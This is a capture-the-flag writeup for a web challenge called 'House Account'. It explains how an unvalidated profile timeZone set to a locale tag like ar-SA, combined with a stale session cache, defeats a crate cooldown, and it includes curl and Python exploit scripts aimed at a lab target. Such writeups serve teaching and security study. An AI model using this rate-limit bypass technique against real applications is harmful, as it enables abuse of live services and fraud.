# House Account — Writeup

**Challenge:** House Account (Arachne / web / js)
**Flag:** `***REDACTED***`
**Target:** `http://target:8080` (Express app, Node 20, better-sqlite3)

## TL;DR (the whole exploit)

The crate game pays out **95Ⱡ** per open but enforces a **1-hour cooldown**. The flag in
the shop costs **670Ⱡ**; you start with **5Ⱡ**. You need **7 crate openings** (5 + 7×95 = 670)
with the cooldown disabled.

The cooldown is disabled by setting your profile `timeZone` to a **locale tag instead of an
IANA timezone** — e.g. `ar-SA`. This makes the crate timestamp formatter fall back to a locale
format that produces **Arabic numerals**, which `new Date(...)` parses as `Invalid Date`, which
collapses the "next allowed open time" to **0**, so `canOpen` is **always true**.

Two non-obvious traps (both verified against a live container and the most likely reason a
solver gets stuck):

1. **`/crate` is a POST route.** A bare `curl $BASE/crate` is a GET → **404**. You MUST send a
   POST (`-X POST` or `-d ""`). Do **not** combine `-X POST` with `-L`, because `-X POST` forces
   POST on the redirect target `/` (which is GET-only) and you get a misleading 404 on the
   follow-up even though the crate itself succeeded. Use `-X POST` **without** `-L` (the 302 is
   the success signal).
2. **You MUST re-login after setting the timezone.** The broken timezone used by `/crate` is the
   **`cached_clock_style` frozen into the session row at session creation**, NOT the user's
   current profile value. `updateProfile` updates the user row but does **not** touch existing
   sessions. So if you set `ar-SA` and keep using the session you registered with, that session
   still caches `UTC` and the cooldown is enforced. Log out (or just log in again) to create a
   **new session** that reads `ar-SA` from the updated user row.

### One-shot verified reproduce (bash)

```bash
BASE=http://target:8080
C=/tmp/ha.txt; rm -f "$C"

# 1. Register an account (creates session #1, cached tz = UTC)
curl -s -c "$C" -b "$C" -d "username=solv&password=p1" -L "$BASE/register" -o /dev/null

# 2. Set profile timeZone = ar-SA (updates the USER row; session #1 still caches UTC)
curl -s -c "$C" -b "$C" -d "username=solv&timeZone=ar-SA" -L "$BASE/profile" -o /dev/null

# 3. Log in again -> new session #2, cached_clock_style = ar-SA (read from user row)
curl -s -c "$C" -b "$C" -d "username=solv&password=p1" -L "$BASE/login" -o /dev/null

# 4. Open the crate 7 times. MUST be POST (no -L; a 302 = success).
#    Cooldown is bypassed because the cached timezone is ar-SA.
for i in $(seq 1 7); do
  curl -s -c "$C" -b "$C" -X POST "$BASE/crate" -o /dev/null -w "crate $i: %{http_code}\n"
done

# 5. Buy the flag. Response is a 200 HTML page (NOT a redirect); the flag is in <code>.
curl -s -c "$C" -b "$C" -d "itemId=flag" "$BASE/buy-item" -o /tmp/buy.html -w "buy: %{http_code}\n"

# 6. Extract the flag from the rendered HTML (.flag-box > code)
grep -oE 'uctf\{[^}]*\}' /tmp/buy.html
```

Expected: `crate 1..7: 302` each, `buy: 200`, then the flag line `uctf{***REDACTED***}`.

---

## Full explanation

### The application

A small market/credits game:

- `POST /register` — create user + session. Balance starts at **5Ⱡ** (`config.js: startingCredits = 5`).
- `POST /login` / `POST /logout` — session management (cookie `house_account_session`).
- `POST /profile` — set `username` (1–20 chars, **required**) and `timeZone` (≤64 chars, **not
  validated as a real IANA zone**, only trimmed).
- `POST /crate` — open a scrap crate: +95Ⱡ (`cratePayout = 95`), but rate-limited to once per
  **1 hour** (`crateCooldownMs = 60*60*1000`).
- `POST /games/roulette` and `POST /games/toss` — fair, RNG, max bet 5Ⱡ. **Not exploitable**
  for meaningful money; do not waste time on them.
- `POST /buy-item` with `itemId=flag` — buy the flag for **670Ⱡ** (`flagPrice = 670`). On
  success the server renders the home page (HTTP **200**) with the flag inside
  `<div class="flag-box"><code>uctf{***REDACTED***}</code></div>` (see `views/partials/shop.ejs`).

Goal: reach ≥670Ⱡ and buy the flag. With a 1-hour crate cooldown you can never get there in
time, so the cooldown must be bypassed.

### The vulnerability: timezone string confusion

In `src/cooldown.js`:

```js
function formatWithTimeZone(date, timeZone) {
  new Intl.DateTimeFormat(displayLocale /* "en-US" */, { timeZone, hour12: false });
  return date.toISOString();            // formatter result is THROWN AWAY
}

function formatWithLocaleFallback(date, timeZone) {
  return date.toLocaleString(timeZone, { hour12: false });  // timeZone used as the LOCALE
}

export function formatCrateTimestamp(date, timeZone = defaultTimeZone) {
  try {
    return formatWithTimeZone(date, timeZone);
  } catch {
    try {
      return formatWithLocaleFallback(date, timeZone);
    } catch {
      return formatWithTimeZone(date, defaultTimeZone);
    }
  }
}
```

`Intl.DateTimeFormat` **validates the `timeZone` option against the IANA timezone database**. A
real zone (`UTC`, `Asia/Tokyo`, …) → no throw → returns a clean ISO string. A **non-zone** value
like `ar-SA` (which is a BCP-47 **locale** tag, Arabic / Saudi Arabia, *not* an IANA zone) makes
the constructor throw a `RangeError: Invalid time zone`.

On that throw, control falls to `formatWithLocaleFallback`, which calls
`date.toLocaleString("ar-SA", …)`. Here `ar-SA` **is** a valid locale, so `toLocaleString`
produces a human-readable string using **Arabic-Indic numerals**, e.g.

```
٢٤‏/٩‏/٢٠٢٦، ١٠:١٢:٥٢
```

(verified live: the exact glyphs vary by Node/V8 version, but it is always non-ISO).

### Why that disables the cooldown

`openCrate()` (`db.js`) stores that Arabic string into the user's `crate_label` (a.k.a.
`lastCrateAt`). Next time `/crate` is hit, `getCooldownState()` runs `rebuildCrateCooldown()`:

```js
export function rebuildCrateCooldown(lastCrateAt) {
  if (!lastCrateAt) return 0;                  // null/empty -> 0
  const lastOpenedAt = new Date(lastCrateAt);  // new Date("٢٤‏/٩‏/٢٠٢٦…") => Invalid Date
  const nextOpenedAt = new Date(lastOpenedAt);
  nextOpenedAt.setMilliseconds(nextOpenedAt.getMilliseconds() + crateCooldownMs); // NaN
  return +nextOpenedAt || 0;                   // +InvalidDate = NaN -> 0
}
```

`new Date(arabicString)` → **`Invalid Date`** (verified live: `isNaN(+parsed) === true`).
`+InvalidDate` is `NaN`, and `NaN || 0` is **`0`**. So `nextAt = 0`, then:

```js
canOpen: now >= nextAt   // now >= 0  =>  true, FOREVER
```

The 1-hour cooldown is gone; you can spam `/crate`.

### The session-cache trap (the real gotcha)

`/crate` does **not** use the user's current profile timezone. It uses the session's
**`cached_clock_style`**:

```js
// routes/market.js
openCrate(req.session.user.id, req.session.cachedTimeZone);
```

That value is written **once**, at session creation:

```js
// db.js createSession()
const user = getUserById(userId);                 // reads user.timezone_label
... INSERT INTO sessions (..., cached_clock_style, ...) VALUES (..., user.timeZone, ...);
```

And `updateProfile()` only updates the `users` row — it never refreshes existing sessions:

```js
// db.js updateProfile()
UPDATE users SET username=?, timezone_label=? WHERE id=?   // sessions untouched
```

So the sequence matters:

| step | user.timezone_label | session #1 cached tz | effective on /crate |
|------|--------------------|-----------------------|----------------------|
| register | UTC | UTC | UTC (cooldown enforced) |
| profile → ar-SA | **ar-SA** | UTC (stale!) | UTC — **cooldown still enforced** |
| login again (session #2) | ar-SA | **ar-SA** | **ar-SA — cooldown BYPASSED** |

Verified live: register + set `ar-SA` + open crate twice **without** re-login → second crate is
blocked with *"not due back for another 60 minute"*. After re-login, all 7 crates succeed.

(Note: `logout` is not strictly required — simply `login` again creates the fresh session. But
`logout` then `login` is cleaner and avoids leftover sessions.)

### Alternative timezone values

Any string that is a valid **locale** but an **invalid IANA zone**, AND whose `toLocaleString`
output is not ISO-8601-parseable, works. Verified canonical choice: **`ar-SA`**. Other examples
that produce non-numeric/non-ISO output include `fa-IR` (Persian) and `th-TH` (Thai, Buddhist
calendar). `ar-SA` is the most reliable across Node versions because Arabic-Indic digits are
never parseable by `new Date()`. Stick with `ar-SA`.

### The math

- Start: 5Ⱡ
- Each crate: +95Ⱡ
- Flag price: 670Ⱡ
- Need: 670 − 5 = 665; 665 / 95 = 7.0 → **exactly 7 crate opens** → 5 + 665 = 670Ⱡ

After buying the flag, balance returns to 0Ⱡ (verified: home page shows `0Ⱡ`).

### Extracting the flag

`POST /buy-item` with `itemId=flag` (and enough balance) makes `purchaseShopItem()` return
`item.kind === "flag"` truthy, so the market route calls `renderHome(..., { claimedFlag: ... })`
instead of redirecting. The response is therefore **HTTP 200 with an HTML body**, and the flag is
rendered by `views/partials/shop.ejs` as:

```html
<div class="flag-box">
  <p class="muted">Counter release</p>
  <code>uctf{***REDACTED***}</code>
</div>
```

Extract with `grep -oE 'uctf\{[^}]*\}'` on the response body. (If the shop seed-order hides the
flag item behind a filler name, note the `itemId` is always the literal `flag` regardless of
display order — `getShopItem("flag", user)` always resolves to the flag item via `flagItem.id`.)

---

## Complete Python exploit (robust, self-contained)

```python
#!/usr/bin/env python3
"""House Account solver: bypass crate cooldown via ar-SA timezone confusion."""
import re
import sys
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://target:8080"
USER, PWD = "solver", "hunter2"

s = requests.Session()  # persists cookies across redirects

# 1. Register
s.post(f"{BASE}/register", data={"username": USER, "password": PWD}, allow_redirects=True)

# 2. Set timeZone = ar-SA (locale, not IANA zone). username is REQUIRED by /profile.
s.post(f"{BASE}/profile", data={"username": USER, "timeZone": "ar-SA"}, allow_redirects=True)

# 3. Re-login to create a NEW session whose cached_clock_style = ar-SA.
#    (logout first is optional; login alone already mints a fresh session.)
s.post(f"{BASE}/logout", allow_redirects=True)
s.post(f"{BASE}/login", data={"username": USER, "password": PWD}, allow_redirects=True)

# 4. Open the crate 7 times. Cooldown is bypassed because cached tz = ar-SA.
for i in range(7):
    r = s.post(f"{BASE}/crate", allow_redirects=True)
    assert r.status_code == 200, f"crate {i+1} failed: {r.status_code}"

# 5. Buy the flag. Response is 200 HTML with the flag in <code>.
r = s.post(f"{BASE}/buy-item", data={"itemId": "flag"}, allow_redirects=True)
m = re.search(r"uctf\{[^}]*\}", r.text)
if not m:
    sys.exit(f"flag not found; status={r.status_code}; balance check needed")
print(m.group(0))
```

Run: `python3 exploit.py http://target:8080`

---

## Why a naive solver fails (debugging notes)

If you observe these, you've hit one of the traps above:

- **`/crate` returns 404** → you sent a GET. Use `POST` (`-X POST` or `-d ""`). Do not use
  `-X POST -L` together (the forced POST on the redirect to `/` is a 404 red herring; drop `-L`).
- **`/crate` works once then says "not due back for another 60 minute(s)"** → your session still
  caches a valid timezone (UTC). You forgot to **re-login** after setting `ar-SA`, so the cached
  value is stale and the cooldown is enforced. Log in again to mint a session with `ar-SA`.
- **`/profile` says "Keep the account name between 1 and 20 characters"** → you omitted the
  required `username` field. `/profile` always wants both `username` and `timeZone`.
- **`/buy-item` redirects to `/#shop`** (302) instead of returning 200 with the flag → balance
  is below 670Ⱡ. Re-check that all 7 crates returned 302/200 and that you re-logged in.
- **Flag grep finds nothing** → you followed a redirect that discarded the HTML body. Hit
  `/buy-item` directly (no `-L`) and grep the raw body; the flag is in `<code>` inside
  `.flag-box`.